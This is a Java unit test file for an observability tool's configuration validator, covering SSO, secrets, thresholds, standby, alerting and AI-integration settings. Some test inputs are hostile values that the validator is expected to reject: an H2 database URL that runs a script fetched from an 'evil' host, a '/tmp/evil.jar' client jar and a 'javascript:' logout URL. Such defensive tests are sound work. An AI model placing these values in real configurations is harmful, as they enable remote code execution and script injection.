package com.on.ebx.observability.config;

import tools.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;

/** Configuration warnings for Lite and Full. */
class ConfigValidatorTest {

    private final ConfigValidator validator = new ConfigValidator(new SecretResolver(new ObjectMapper()));

    private static final String BASE = String.join("\n",
            "obs.instances[0].id=prod",
            "obs.instances[0].environment=prod",
            "obs.instances[0].base-url=https://ebx-prod:8443",
            "obs.security.admin.password=env:OBS_TEST_ADMIN",
            "");

    private List<ConfigValidator.Warning> validate(String text) throws Exception {
        return validator.validate(ConfigService.bind(text), null);
    }

    /** A secret as a file: reference (passwords in the settings are never plain text). */
    private static String ref(Path tmp, String name, String value) throws Exception {
        Path f = tmp.resolve(name + ".txt");
        Files.writeString(f, value);
        return "file:" + f.toString().replace('\\', '/');
    }

    private static boolean has(List<ConfigValidator.Warning> ws, ConfigValidator.Level level, String keyPart) {
        return ws.stream().anyMatch(w -> w.level() == level && w.key().contains(keyPart));
    }

    /** The identity provider's sign-out address must be https (http only on localhost). */
    @Test
    void theSignOutAddressOfTheIdentityProviderMustBeHttps() throws Exception {
        String oidc = BASE + "obs.security.sso.type=oidc\nobs.security.sso.oidc.issuer-uri=https://idp.example.com\n"
                + "obs.security.sso.oidc.client-id=obs\nobs.security.sso.admin-users=jane\n";
        assertThat(has(validate(oidc), ConfigValidator.Level.WARNING, "logout-url")).isFalse();
        assertThat(has(validate(oidc + "obs.security.sso.logout-url=https://idp.example.com/logout?post_logout_redirect_uri={return}\n"),
                ConfigValidator.Level.WARNING, "logout-url")).isFalse();
        assertThat(has(validate(oidc + "obs.security.sso.logout-url=http://localhost:8080/logout\n"), ConfigValidator.Level.WARNING, "logout-url")).isFalse();
        assertThat(has(validate(oidc + "obs.security.sso.logout-url=http://idp.example.com/logout\n"), ConfigValidator.Level.WARNING, "logout-url")).isTrue();
        assertThat(has(validate(oidc + "obs.security.sso.logout-url=javascript:alert(1)\n"), ConfigValidator.Level.WARNING, "logout-url")).isTrue();
    }

    /** Turning the built-in accounts off is told to be without effect while single sign-on is off (nobody is locked out). */
    @Test
    void builtInAccountsOffNeedsSingleSignOnOn() throws Exception {
        assertThat(has(validate(BASE), ConfigValidator.Level.WARNING, "built-in")).isFalse();
        assertThat(has(validate(BASE + "obs.security.built-in.enabled=false\n"), ConfigValidator.Level.WARNING, "built-in")).isTrue();
        String on = BASE + "obs.security.sso.type=oidc\nobs.security.sso.oidc.issuer-uri=https://idp.example.com\n"
                + "obs.security.sso.oidc.client-id=obs\nobs.security.sso.enabled=true\nobs.security.built-in.enabled=false\n";
        assertThat(has(validate(on + "obs.security.sso.admin-users=jane\n"), ConfigValidator.Level.WARNING, "built-in")).isFalse();
        // with the built-in accounts off, single sign-on must give someone the admin role
        assertThat(has(validate(on), ConfigValidator.Level.ERROR, "admin-users")).isTrue();
    }

    @Test
    void timeAllowedToStartMustBeSensible() throws Exception {
        assertThat(has(validate(BASE), ConfigValidator.Level.WARNING, "startup-grace")).isFalse();
        assertThat(has(validate(BASE + "obs.thresholds.startup-grace=0\n"), ConfigValidator.Level.WARNING, "startup-grace")).isFalse();
        assertThat(has(validate(BASE + "obs.thresholds.startup-grace=-5m\n"), ConfigValidator.Level.WARNING, "startup-grace")).isTrue();
        assertThat(has(validate(BASE + "obs.thresholds.startup-grace=3h\n"), ConfigValidator.Level.WARNING, "startup-grace")).isTrue();
    }

    @Test
    void diskLimitsAndTheRepositoryFolderAreChecked(@TempDir Path tmp) throws Exception {
        assertThat(has(validate(BASE), ConfigValidator.Level.WARNING, "disk-")).isFalse();
        assertThat(has(validate(BASE + "obs.thresholds.disk-read-slow=0ms\n"), ConfigValidator.Level.WARNING, "disk-read-slow")).isTrue();
        assertThat(has(validate(BASE + "obs.thresholds.disk-write-slow=-1ms\n"), ConfigValidator.Level.WARNING, "disk-write-slow")).isTrue();
        assertThat(has(validate(BASE + "obs.thresholds.disk-read-slow=5ms\nobs.thresholds.disk-write-slow=20ms\n"),
                ConfigValidator.Level.WARNING, "disk-")).isFalse();
        Path repo = Files.createDirectories(tmp.resolve("ebxRepository"));
        assertThat(has(validate(BASE + "obs.instances[0].storage.repository-dir=" + repo.toString().replace('\\', '/') + "\n"),
                ConfigValidator.Level.WARNING, "storage.repository-dir")).isFalse();
        assertThat(has(validate(BASE + "obs.instances[0].storage.repository-dir=" + tmp.resolve("missing").toString().replace('\\', '/') + "\n"),
                ConfigValidator.Level.WARNING, "storage.repository-dir")).isTrue();
    }

    @Test
    void emptyConfigurationIsAnError() throws Exception {
        assertThat(has(validate(""), ConfigValidator.Level.ERROR, "obs.instances")).isTrue();
    }

    @Test
    void anOlderPlainModeIsOnlyANoteAndPlainPasswordsAreStillRefused() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE.replace("https://ebx-prod:8443", "ebx-prod")
                + "obs.secrets.mode=plain\nobs.instances[0].user=obs-reader\nobs.instances[0].password=plain-text\n");
        assertThat(has(ws, ConfigValidator.Level.ERROR, "base-url")).isTrue();
        assertThat(ws).anyMatch(w -> w.level() == ConfigValidator.Level.INFO && w.key().equals("obs.secrets.mode") && w.message().contains("always encrypted"));
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.instances[0].password")).isTrue();
    }

    /** The built-in viewer and operator accounts are gone: a password still set for one is a warning, a user name alone a note. */
    @Test
    void theRetiredViewerAndOperatorAccountsAreReported() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + "obs.security.viewer.user=viewer\nobs.security.viewer.password=env:OBS_TEST_VIEWER\n"
                + "obs.security.operator.user=operator\n");
        assertThat(ws).anyMatch(w -> w.level() == ConfigValidator.Level.WARNING && w.key().equals("obs.security.viewer.password")
                && w.message().contains("add a named user with the viewer role"));
        assertThat(ws).anyMatch(w -> w.level() == ConfigValidator.Level.INFO && w.key().equals("obs.security.operator.user"));
        assertThat(validate(BASE)).noneMatch(w -> w.key().startsWith("obs.security.viewer") || w.key().startsWith("obs.security.operator"));
        assertThat(ConfigValidator.secretValues(ConfigService.bind(BASE + "obs.security.viewer.password=env:X\n"))).doesNotContainKey("obs.security.viewer.password");
    }

    @Test
    void passwordsAreEncryptedByDefault() throws Exception {
        // a plain password in the file is not used until it is encrypted (at the next start)
        List<ConfigValidator.Warning> ws = validate(BASE + "obs.instances[0].user=obs-reader\nobs.instances[0].password=plain-text\n");
        assertThat(ws).anyMatch(w -> w.level() == ConfigValidator.Level.ERROR && w.key().equals("obs.instances[0].password")
                && w.message().contains("restart the service"));
        // the default key is made at start: nothing to report before
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.secrets.master-key")).isFalse();
    }

    @Test
    void encryptedModeRefusesPlainPasswordsAndNeedsTheKey() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + "obs.secrets.mode=encrypted\nobs.secrets.master-key=env:OBS_TEST_NO_SUCH_KEY\n"
                + "obs.instances[0].user=obs-reader\nobs.instances[0].password=plain-text\n");
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.instances[0].password")).isTrue();
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.secrets.master-key")).isTrue();
    }

    @Test
    void masterKeyWrittenInTheFileIsAWarning() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + "obs.secrets.master-key=0123456789abcdef0123456789\n");
        assertThat(has(ws, ConfigValidator.Level.WARNING, "obs.secrets.master-key")).isTrue();
    }

    @Test
    void liteIgnoresFullSettingsWithAnInfo() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + "obs.edition=lite\nobs.full.oncall.provider=pagerduty\n");
        assertThat(has(ws, ConfigValidator.Level.INFO, "obs.edition")).isTrue();
        assertThat(has(ws, ConfigValidator.Level.ERROR, "pagerduty")).isFalse();
    }

    @Test
    void fullReportsMissingFullSettings() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + String.join("\n",
                "obs.edition=full",
                "obs.full.oncall.provider=pagerduty",
                "obs.full.archive.enabled=true",
                ""));
        assertThat(has(ws, ConfigValidator.Level.ERROR, "pagerduty-routing-key")).isTrue();
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.full.archive.url")).isTrue();
    }

    @Test
    void automaticFailoverNeedsAMonitoredDatabase() throws Exception {
        String standby = String.join("\n",
                "obs.edition=full",
                "obs.instances[0].database.enabled=false",
                "obs.instances[0].standby.mode=activate",
                "obs.instances[0].standby.url=http://ebx-standby:8080",
                "obs.instances[0].standby.activation-key=Standby2026Key", "");
        List<ConfigValidator.Warning> ws = validate(BASE + standby + "obs.instances[0].standby.trigger=automatic\n");
        assertThat(has(ws, ConfigValidator.Level.ERROR, "standby.trigger")).isTrue();
        assertThat(has(ws, ConfigValidator.Level.INFO, "database.enabled")).isTrue();
        // manual (the default) does not need it
        assertThat(has(validate(BASE + standby), ConfigValidator.Level.ERROR, "standby.trigger")).isFalse();
    }

    @Test
    void jmxNeedsAPortOrLocalMode() throws Exception {
        assertThat(has(validate(BASE + "obs.instances[0].jmx.enabled=true\n"), ConfigValidator.Level.ERROR, "jmx")).isTrue();
        assertThat(has(validate(BASE + "obs.instances[0].jmx.enabled=true\nobs.instances[0].jmx.local=true\n"),
                ConfigValidator.Level.ERROR, "jmx")).isFalse();
        assertThat(has(validate(BASE + "obs.instances[0].jmx.enabled=true\nobs.instances[0].jmx.url=rmi://x\n"),
                ConfigValidator.Level.ERROR, "jmx.url")).isTrue();
    }

    @Test
    void alertChannelsOfDisabledOrSilentEnvironmentsNeedNoMailSetup() throws Exception {
        String text = BASE + String.join("\n",
                "obs.instances[0].environment=FT",
                "obs.environments.ft.alerts.critical=none",
                "obs.environments.ft.alerts.warning=none",
                "obs.instances[1].id=prod2",
                "obs.instances[1].environment=prod",
                "obs.instances[1].base-url=https://ebx-prod2:8443",
                "obs.instances[1].enabled=false",
                "obs.environments.prod.alerts.critical=email,webhook",
                "");
        List<ConfigValidator.Warning> ws = validate(text);
        assertThat(has(ws, ConfigValidator.Level.WARNING, "obs.mail")).isFalse();
        assertThat(has(ws, ConfigValidator.Level.WARNING, "webhook")).isFalse();
        assertThat(ConfigService.bind(text).policyFor("FT").getAlerts().getCritical()).isEqualTo("none");
    }


    @Test
    void eachEnvironmentStandbyIsChecked() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + String.join("\n",
                "obs.instances[0].standby.mode=activate",
                "obs.instances[0].standby.url=ebx-standby:8080",
                ""));
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.instances[0].standby.url")).isTrue();
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.instances[0].standby.activation-key")).isTrue();
    }
    @Test
    void mcpIsOnByDefaultAndQuietWithoutTokens() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE);
        assertThat(has(ws, ConfigValidator.Level.INFO, "obs.ai.mcp.tokens")).isTrue();
        assertThat(has(ws, ConfigValidator.Level.WARNING, "obs.ai.mcp.tokens")).isFalse();
        assertThat(new ObsConfig().getAi().getMcp().isEnabled()).isTrue();
    }

    @Test
    void theFreeGeminiPresetIsValidAndAnUnknownReasoningEffortIsNot(@TempDir Path tmp) throws Exception {
        String gemini = BASE + String.join("\n",
                "obs.ai.llm.provider=openai-compatible",
                "obs.ai.llm.endpoint=https://generativelanguage.googleapis.com/v1beta/openai",
                "obs.ai.llm.model=gemini-3.8-flash",
                "obs.ai.llm.api-key=" + ref(tmp, "api-key", "test-key"),
                "obs.ai.llm.reasoning-effort=low", "");
        List<ConfigValidator.Warning> ok = validate(gemini);
        assertThat(ok).noneMatch(w -> w.key().startsWith("obs.ai.llm") && w.level() != ConfigValidator.Level.INFO);
        assertThat(ConfigService.bind(gemini).getAi().getLlm().getReasoningEffort()).isEqualTo("low");
        assertThat(has(validate(gemini.replace("effort=low", "effort=fast")), ConfigValidator.Level.ERROR, "obs.ai.llm.reasoning-effort")).isTrue();
    }

    @Test
    void tokensMustBeLongEnoughAndPrometheusAsksForOne(@TempDir Path tmp) throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + String.join("\n",
                "obs.ai.mcp.tokens[0].client=claude",
                "obs.ai.mcp.tokens[0].token=" + ref(tmp, "short", "too-short"),
                "obs.ai.mcp.tokens[1].client=copilot",
                "obs.ai.mcp.tokens[1].token=" + ref(tmp, "long", "0123456789abcdefghijklmnopqrstuvwxyz"),
                "obs.ai.mcp.tokens[2].client=empty",
                ""));
        assertThat(ws).anyMatch(w -> w.level() == ConfigValidator.Level.ERROR && w.key().equals("obs.ai.mcp.tokens[0].token")
                && w.message().contains("at least 32"));
        assertThat(ws).noneMatch(w -> w.key().equals("obs.ai.mcp.tokens[1].token"));
        assertThat(ws).anyMatch(w -> w.key().equals("obs.ai.mcp.tokens[2].token") && w.message().contains("this assistant cannot connect"));
        // scraping is not open by default: without a token, a note says how to scrape
        assertThat(has(ws, ConfigValidator.Level.INFO, "obs.metrics.prometheus.token")).isTrue();
        assertThat(ConfigService.bind(BASE).getMetrics().getPrometheus().isPublic()).isFalse();
        assertThat(has(validate(BASE + "obs.metrics.prometheus.public=true\n"), ConfigValidator.Level.INFO, "obs.metrics.prometheus.token")).isFalse();
        assertThat(has(validate(BASE + "obs.metrics.prometheus.token=abc\n"), ConfigValidator.Level.ERROR, "obs.metrics.prometheus.token")).isTrue();
    }

    @Test
    void unsafeConnectionSettingsAndBadProxyAddressesAreErrors() throws Exception {
        List<ConfigValidator.Warning> ws = validate(BASE + String.join("\n",
                "obs.instances[0].database.url=jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'",
                "obs.instances[0].jmx.enabled=true",
                "obs.instances[0].jmx.url=service:jmx:remote+http://ebx:9990",
                "obs.instances[0].jmx.client-jar=/tmp/evil.jar",
                "obs.server.trusted-proxies=10.0.0.5, proxy.example.com, ::1",
                ""));
        assertThat(has(ws, ConfigValidator.Level.ERROR, "obs.instances[0].database.url")).isTrue();
        assertThat(ws).anyMatch(w -> w.key().equals("obs.instances[0].jmx.client-jar") && w.message().contains("Only the JBoss"));
        assertThat(ws).filteredOn(w -> w.key().equals("obs.server.trusted-proxies")).hasSize(1)
                .allMatch(w -> w.message().contains("proxy.example.com"));
        assertThat(ConfigService.bind(BASE + "obs.server.trusted-proxies=10.0.0.5, proxy.example.com, ::1\n").getServer().trustedProxyList())
                .containsExactly("10.0.0.5", "::1");
    }

    @Test
    void peopleRotasAndWindowsAreChecked() throws Exception {
        String dest = BASE + "obs.mail.host=smtp.example.com\nobs.notify.destinations[0].name=Ops\nobs.notify.destinations[0].type=email\n"
                + "obs.notify.destinations[0].to=ops@example.com\nobs.people[0].name=Ann\nobs.people[0].email=ann@example.com\n"
                + "obs.notify.rotas[0].name=Night\nobs.notify.rotas[0].people=Ann\n";
        String routes = "obs.notify.routes[0].environment-type=*\nobs.notify.routes[0].critical=Ops, Night, Ann\n";
        assertThat(has(validate(dest + routes), ConfigValidator.Level.ERROR, "obs.notify")).isFalse();
        assertThat(has(validate(dest + routes), ConfigValidator.Level.ERROR, "obs.people")).isFalse();
        assertThat(has(validate(dest + "obs.notify.routes[0].critical=Nobody\n"), ConfigValidator.Level.ERROR, "routes[0].critical")).isTrue();
        assertThat(has(validate(dest + "obs.notify.rotas[1].name=Day\nobs.notify.rotas[1].people=Zed\n"), ConfigValidator.Level.ERROR, "rotas[1].people")).isTrue();
        assertThat(has(validate(dest + "obs.notify.maintenance[0].weekly=sometimes\n"), ConfigValidator.Level.ERROR, "maintenance[0]")).isTrue();
        assertThat(has(validate(dest + "obs.notify.maintenance[0].weekly=SUN 02:00-04:00\n"), ConfigValidator.Level.ERROR, "maintenance[0]")).isFalse();
        assertThat(has(validate(dest + "obs.notify.wait.dsik=5m\n"), ConfigValidator.Level.WARNING, "wait.dsik")).isTrue();
        assertThat(has(validate(dest + "obs.server.public-url=obs.example.com\n"), ConfigValidator.Level.ERROR, "public-url")).isTrue();
        assertThat(has(validate(dest + "obs.notify.mode=expert\n"), ConfigValidator.Level.WARNING, "obs.notify.mode")).isTrue();
        assertThat(has(validate(dest + "obs.notify.mode=advanced\n"), ConfigValidator.Level.WARNING, "obs.notify.mode")).isFalse();
    }

    @Test
    void licenseLimitsMustWarnBeforeTheyTurnCritical() throws Exception {
        assertThat(has(validate(BASE), ConfigValidator.Level.WARNING, "license")).isFalse();
        assertThat(has(validate(BASE + "obs.thresholds.license-trial-warning-days=5\n"), ConfigValidator.Level.WARNING, "license-trial-warning-days")).isTrue();
        assertThat(has(validate(BASE + "obs.instances[0].license.warning-days=30\n"), ConfigValidator.Level.WARNING, "obs.instances[0].license.warning-days")).isTrue();
        assertThat(has(validate(BASE + "obs.instances[0].license.warning-days=90\nobs.instances[0].license.critical-days=30\n"),
                ConfigValidator.Level.WARNING, "license")).isFalse();
    }

    @Test
    void theContextPathIsCleanedAndAWrongOneIsReported() throws Exception {
        assertThat(ObsConfig.Server.cleanContextPath(null)).isEmpty();
        assertThat(ObsConfig.Server.cleanContextPath(" / ")).isEmpty();
        assertThat(ObsConfig.Server.cleanContextPath("ebx-observability")).isEqualTo("/ebx-observability");
        assertThat(ObsConfig.Server.cleanContextPath("/ebx-observability//")).isEqualTo("/ebx-observability");
        assertThat(ObsConfig.Server.cleanContextPath("/tools/obs_1.2~x")).isEqualTo("/tools/obs_1.2~x");
        for (String wrong : new String[] {"/a b", "/../x", "/a//b", "/.hidden", "/a?b", "/a#b", "/é", "/a\\b", "http://host/x"}) {
            assertThat(ObsConfig.Server.cleanContextPath(wrong)).as(wrong).isNull();
        }
        assertThat(has(validate(BASE + "obs.server.context-path=/ebx-observability/\n"), ConfigValidator.Level.ERROR, "context-path")).isFalse();
        assertThat(has(validate(BASE), ConfigValidator.Level.ERROR, "context-path")).isFalse();
        // not set: /ebx-observability; set blank or to /: the root of the port
        assertThat(ConfigService.bind(BASE).getServer().getContextPath()).isEqualTo("/ebx-observability");
        assertThat(ObsConfig.Server.cleanContextPath(ConfigService.bind(BASE + "obs.server.context-path=\n").getServer().getContextPath())).isEmpty();
        assertThat(ObsConfig.Server.cleanContextPath(ConfigService.bind(BASE + "obs.server.context-path=/\n").getServer().getContextPath())).isEmpty();
        assertThat(has(validate(BASE + "obs.server.context-path=/ebx observability\n"), ConfigValidator.Level.ERROR, "obs.server.context-path")).isTrue();
    }
}
